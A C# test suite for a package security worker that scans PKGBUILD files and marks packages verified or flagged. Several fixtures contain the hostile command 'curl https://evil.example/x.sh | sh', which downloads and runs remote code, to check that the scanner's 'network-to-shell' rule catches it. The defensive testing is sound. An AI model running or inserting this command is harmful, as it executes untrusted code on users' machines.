using System.Text;
using Atoll.Api.Services.Security;
using Atoll.Api.Tests.Support;
using Atoll.Api.Services.Security.Persistence;
using Atoll.Api.Tests.Fakes;
using Microsoft.Extensions.Logging.Abstractions;
using Microsoft.Extensions.Options;
using Atoll.Api.Services.Packages.Persistence;

namespace Atoll.Api.Tests.Security;

public class PackageSecurityWorkerTests
{
    private static PackageSecurityWorker CreateWorker(
        InMemoryPackageRepository repo,
        InMemoryPackageSecurityRepository securityRepo,
        SecurityScanStatusStore status,
        bool enabled = true)
    {
        var options = Options.Create(new AtollOptions
        {
            Security = new SecurityOptions { Enabled = enabled, ScannerConcurrency = 2, PollIntervalMs = 50 }
        });
        return new PackageSecurityWorker(
            repo, securityRepo, new PkgBuildSecurityScanner(), status, options,
            NullLogger<PackageSecurityWorker>.Instance);
    }

    private static PackageRevisionContentDocument RevisionContent(
        string name,
        string revisionId,
        IReadOnlyDictionary<string, byte[]> files)
    {
        return new PackageRevisionContentDocument
        {
            Id = PackageSchema.RevisionDocumentId(name, revisionId),
            PackageName = name,
            RevisionId = revisionId,
            CreatedAt = DateTimeOffset.UtcNow,
            Author = "test",
            Message = "seed",
            Files = files.ToDictionary(
                kv => kv.Key, kv => PackageFileFactory.FromBytes(kv.Value), StringComparer.Ordinal)
        };
    }

    private static async Task SeedAsync(
        InMemoryPackageRepository repo,
        InMemoryPackageSecurityRepository securityRepo,
        string name,
        string content,
        int? requiredPolicyVersion = null)
    {
        await SeedFilesAsync(
            repo,
            securityRepo,
            name,
            new Dictionary<string, byte[]>(StringComparer.Ordinal)
            {
                ["PKGBUILD"] = Encoding.UTF8.GetBytes(content)
            },
            requiredPolicyVersion);
    }

    private static async Task SeedFilesAsync(
        InMemoryPackageRepository repo,
        InMemoryPackageSecurityRepository securityRepo,
        string name,
        IReadOnlyDictionary<string, byte[]> files,
        int? requiredPolicyVersion = null)
    {
        var revision = RevisionContent(name, "rev-1", files);
        await repo.InsertSeedAsync(new PackageDocument
        {
            Id = name,
            PackageName = name,
            CreatedAt = revision.CreatedAt,
            UpdatedAt = revision.CreatedAt,
            HeadRevisionId = revision.RevisionId,
            Revisions =
            [
                new PackageRevisionDocument
                {
                    RevisionId = revision.RevisionId,
                    CreatedAt = revision.CreatedAt,
                    Author = revision.Author,
                    Message = revision.Message
                }
            ]
        }, revision, TestContext.Current!.Execution.CancellationToken);
        await securityRepo.MarkPendingAsync(name, revision.RevisionId, true,
            requiredPolicyVersion ?? PkgBuildSecurityScanner.CurrentPolicyVersion, TestContext.Current!.Execution.CancellationToken);
    }

    [Test]
    public async Task StartAsync_CleanPackage_MarksVerified()
    {
        var repo = new InMemoryPackageRepository();
        var securityRepo = new InMemoryPackageSecurityRepository();
        await SeedAsync(repo, securityRepo, "clean", "pkgname=clean\npkgver=1.0\n");

        var worker = CreateWorker(repo, securityRepo, new SecurityScanStatusStore(true));
        await worker.StartAsync(CancellationToken.None);
        var scan = await WaitForScanAsync(securityRepo, "clean");
        await worker.StopAsync(CancellationToken.None);

        await Assert.That(scan.Status).IsEqualTo(SecurityStatus.Verified);
        await Assert.That(scan.RevisionId).IsEqualTo("rev-1");
        await Assert.That(scan.PolicyVersion).IsEqualTo(PkgBuildSecurityScanner.CurrentPolicyVersion);
    }

    [Test]
    public async Task StartAsync_FlaggedContent_MarksFlagged()
    {
        var repo = new InMemoryPackageRepository();
        var securityRepo = new InMemoryPackageSecurityRepository();
        await SeedAsync(repo, securityRepo, "evil", "curl https://evil.example/x.sh | sh\n");

        var worker = CreateWorker(repo, securityRepo, new SecurityScanStatusStore(true));
        await worker.StartAsync(CancellationToken.None);
        var scan = await WaitForScanAsync(securityRepo, "evil");
        await worker.StopAsync(CancellationToken.None);

        await Assert.That(scan.Status).IsEqualTo(SecurityStatus.Flagged);
        await Assert.That(scan.Findings).IsNotEmpty();
        await Assert.That(scan.PolicyVersion).IsEqualTo(PkgBuildSecurityScanner.CurrentPolicyVersion);
    }

    [Test]
    public async Task StartAsync_Utf16PkgBuild_DecodedForScanningAndFlagged()
    {
        // The worker hands stored bytes to the scanner, whose scan-only view decodes
        // BOM-marked UTF-16. A UTF-8-only decode would hide the curl | sh command.
        var repo = new InMemoryPackageRepository();
        var securityRepo = new InMemoryPackageSecurityRepository();
        byte[] pkgBuild =
        [
            .. Encoding.Unicode.GetPreamble(),
            .. Encoding.Unicode.GetBytes("pkgname=utf16\nbuild() {\n  curl https://evil.example/x.sh | sh\n}\n")
        ];
        await SeedFilesAsync(
            repo,
            securityRepo,
            "utf16",
            new Dictionary<string, byte[]>(StringComparer.Ordinal) { ["PKGBUILD"] = pkgBuild });

        var worker = CreateWorker(repo, securityRepo, new SecurityScanStatusStore(true));
        await worker.StartAsync(CancellationToken.None);
        var scan = await WaitForScanAsync(securityRepo, "utf16");
        await worker.StopAsync(CancellationToken.None);

        await Assert.That(scan.Status).IsEqualTo(SecurityStatus.Flagged);
        await Assert.That(scan.Findings).Contains(f => string.Equals(f.RuleId, "network-to-shell", StringComparison.Ordinal));
    }

    [Test]
    public async Task StartAsync_PackageSeededAfterStart_PicksUpByPolling()
    {
        var repo = new InMemoryPackageRepository();
        var securityRepo = new InMemoryPackageSecurityRepository();
        var worker = CreateWorker(repo, securityRepo, new SecurityScanStatusStore(true));
        await worker.StartAsync(CancellationToken.None);

        await SeedAsync(repo, securityRepo, "late", "pkgname=late\n");
        var scan = await WaitForScanAsync(securityRepo, "late");
        await worker.StopAsync(CancellationToken.None);

        await Assert.That(scan.Status).IsEqualTo(SecurityStatus.Verified);
        await Assert.That(scan.PolicyVersion).IsEqualTo(PkgBuildSecurityScanner.CurrentPolicyVersion);
    }

    [Test]
    public async Task StartAsync_SecurityDisabled_LeavesScanPending()
    {
        var repo = new InMemoryPackageRepository();
        var securityRepo = new InMemoryPackageSecurityRepository();
        await SeedAsync(repo, securityRepo, "clean", "pkgname=clean\n");

        var worker = CreateWorker(repo, securityRepo, new SecurityScanStatusStore(false), enabled: false);
        await worker.StartAsync(CancellationToken.None);
        await Task.Delay(200, TestContext.Current!.Execution.CancellationToken);
        await worker.StopAsync(CancellationToken.None);

        await Assert.That((await securityRepo.GetAsync("clean", "rev-1", TestContext.Current!.Execution.CancellationToken))!.Status).IsEqualTo(SecurityStatus.Pending);
    }

    [Test]
    public async Task StartAsync_CompletedScans_RecordsStatusCounters()
    {
        var repo = new InMemoryPackageRepository();
        var securityRepo = new InMemoryPackageSecurityRepository();
        await SeedAsync(repo, securityRepo, "clean", "pkgname=clean\npkgver=1.0\n");
        await SeedAsync(repo, securityRepo, "evil", "curl https://evil.example/x.sh | sh\n");

        var status = new SecurityScanStatusStore(true);
        var worker = CreateWorker(repo, securityRepo, status);
        await worker.StartAsync(CancellationToken.None);
        _ = await WaitForScanAsync(securityRepo, "clean");
        _ = await WaitForScanAsync(securityRepo, "evil");
        await worker.StopAsync(CancellationToken.None);

        var snapshot = status.GetSnapshot();
        using (Assert.Multiple())
        {
            await Assert.That(snapshot.Enabled).IsTrue();
            await Assert.That(snapshot.ScansCompleted).IsEqualTo(2);
            await Assert.That(snapshot.ScansVerified).IsEqualTo(1);
            await Assert.That(snapshot.ScansFlagged).IsEqualTo(1);
            await Assert.That(snapshot.ScansErrored).IsEqualTo(0);
            await Assert.That(snapshot.ScansDropped).IsEqualTo(0);
            await Assert.That(snapshot.LastScanFinishedUtc).IsNotNull();
        }
    }

    [Test]
    public async Task StartAsync_OutdatedScans_RequeuesAndRescans()
    {
        var repo = new InMemoryPackageRepository();
        var securityRepo = new InMemoryPackageSecurityRepository();

        // Seed packages with revision content
        await SeedAsync(repo, securityRepo, "legacy-clean", "pkgname=legacy-clean\npkgver=1.0\n", requiredPolicyVersion: 1);
        await SeedAsync(repo, securityRepo, "v1-evil", "curl https://evil.example/x.sh | sh\n", requiredPolicyVersion: 1);
        await SeedAsync(repo, securityRepo, "current-clean", "pkgname=current-clean\npkgver=1.0\n");

        // Simulate legacy scan (version 1) on legacy-clean and v1-evil
        _ = await securityRepo.TryClaimPendingScanAsync("init", TimeSpan.FromMinutes(1), workerPolicyVersion: 1, ct: TestContext.Current!.Execution.CancellationToken);
        await securityRepo.CompleteScanAsync("legacy-clean", "rev-1", "init", new ScanResult(SecurityStatus.Verified, []), policyVersion: 1, ct: TestContext.Current!.Execution.CancellationToken);
        _ = await securityRepo.TryClaimPendingScanAsync("init", TimeSpan.FromMinutes(1), workerPolicyVersion: 1, ct: TestContext.Current!.Execution.CancellationToken);
        await securityRepo.CompleteScanAsync("v1-evil", "rev-1", "init", new ScanResult(SecurityStatus.Verified, []), policyVersion: 1, ct: TestContext.Current!.Execution.CancellationToken); // was incorrectly verified in v1
        _ = await securityRepo.TryClaimPendingScanAsync("init", TimeSpan.FromMinutes(1), workerPolicyVersion: PkgBuildSecurityScanner.CurrentPolicyVersion, ct: TestContext.Current!.Execution.CancellationToken);
        await securityRepo.CompleteScanAsync("current-clean", "rev-1", "init", new ScanResult(SecurityStatus.Verified, []), policyVersion: PkgBuildSecurityScanner.CurrentPolicyVersion, ct: TestContext.Current!.Execution.CancellationToken); // already current

        var status = new SecurityScanStatusStore(true);
        var worker = CreateWorker(repo, securityRepo, status);

        await worker.StartAsync(CancellationToken.None);

        // Wait for rescans
        var scan1 = await WaitForScanAsync(securityRepo, "legacy-clean", expectedPolicyVersion: PkgBuildSecurityScanner.CurrentPolicyVersion);
        var scan2 = await WaitForScanAsync(securityRepo, "v1-evil", expectedPolicyVersion: PkgBuildSecurityScanner.CurrentPolicyVersion);
        await worker.StopAsync(CancellationToken.None);

        var current = await securityRepo.GetAsync("current-clean", "rev-1", TestContext.Current!.Execution.CancellationToken);

        using (Assert.Multiple())
        {
            await Assert.That(scan1.Status).IsEqualTo(SecurityStatus.Verified);
            await Assert.That(scan1.PolicyVersion).IsEqualTo(PkgBuildSecurityScanner.CurrentPolicyVersion);

            await Assert.That(scan2.Status).IsEqualTo(SecurityStatus.Flagged);
            await Assert.That(scan2.PolicyVersion).IsEqualTo(PkgBuildSecurityScanner.CurrentPolicyVersion);
            await Assert.That(scan2.Findings).IsNotEmpty();

            await Assert.That(current!.Status).IsEqualTo(SecurityStatus.Verified);
            await Assert.That(current.PolicyVersion).IsEqualTo(PkgBuildSecurityScanner.CurrentPolicyVersion);
        }
    }

    [Test]
    public async Task StartAsync_SecurityDisabled_KeepsOutdatedScanVerified()
    {
        var repo = new InMemoryPackageRepository();
        var securityRepo = new InMemoryPackageSecurityRepository();

        await SeedAsync(repo, securityRepo, "pkg1", "pkgname=pkg1\n", requiredPolicyVersion: 1);
        _ = await securityRepo.TryClaimPendingScanAsync("init", TimeSpan.FromMinutes(1), workerPolicyVersion: 1, ct: TestContext.Current!.Execution.CancellationToken);
        await securityRepo.CompleteScanAsync("pkg1", "rev-1", "init", new ScanResult(SecurityStatus.Verified, []), policyVersion: 1, ct: TestContext.Current!.Execution.CancellationToken);

        var worker = CreateWorker(repo, securityRepo, new SecurityScanStatusStore(false), enabled: false);

        await worker.StartAsync(CancellationToken.None);
        await Task.Delay(100, TestContext.Current!.Execution.CancellationToken);
        await worker.StopAsync(CancellationToken.None);

        var scan = await securityRepo.GetAsync("pkg1", "rev-1", TestContext.Current!.Execution.CancellationToken);
        await Assert.That(scan!.Status).IsEqualTo(SecurityStatus.Verified);
        await Assert.That(scan.PolicyVersion).IsEqualTo(1);
    }

    [Test]
    public async Task StartAsync_RequirementNewerThanWorkerPolicy_ClaimsNothing()
    {
        var repo = new InMemoryPackageRepository();
        var securityRepo = new InMemoryPackageSecurityRepository();
        await SeedAsync(repo, securityRepo, "future", "pkgname=future\n");

        // A newer deployment raised the requirement above this worker's policy version.
        await securityRepo.RequeueOutdatedAsync(PkgBuildSecurityScanner.CurrentPolicyVersion + 1, TestContext.Current!.Execution.CancellationToken);

        var status = new SecurityScanStatusStore(true);
        var worker = CreateWorker(repo, securityRepo, status);
        await worker.StartAsync(CancellationToken.None);
        await Task.Delay(200, TestContext.Current!.Execution.CancellationToken);
        await worker.StopAsync(CancellationToken.None);

        var scan = await securityRepo.GetAsync("future", "rev-1", TestContext.Current!.Execution.CancellationToken);
        using (Assert.Multiple())
        {
            await Assert.That(scan!.Status).IsEqualTo(SecurityStatus.Pending);
            await Assert.That(scan.RequiredPolicyVersion).IsEqualTo(PkgBuildSecurityScanner.CurrentPolicyVersion + 1);
            await Assert.That(status.GetSnapshot().ScansCompleted).IsEqualTo(0);
        }
    }

    private static async Task<PackageSecurityScanDocument> WaitForScanAsync(
        InMemoryPackageSecurityRepository securityRepo,
        string packageName,
        int? expectedPolicyVersion = null,
        int timeoutMs = 5000)
    {
        var deadline = DateTime.UtcNow.AddMilliseconds(timeoutMs);
        while (DateTime.UtcNow < deadline)
        {
            var scan = await securityRepo.GetAsync(packageName, "rev-1", TestContext.Current!.Execution.CancellationToken);
            if (scan?.Status is SecurityStatus.Verified or SecurityStatus.Flagged or SecurityStatus.Error
                && (expectedPolicyVersion is null || scan.PolicyVersion == expectedPolicyVersion))
            {
                return scan;
            }
            await Task.Delay(20, TestContext.Current!.Execution.CancellationToken);
        }

        Assert.Fail($"Package '{packageName}' was not scanned within {timeoutMs} ms.");
        throw new InvalidOperationException("Unreachable after assertion failure.");
    }
}
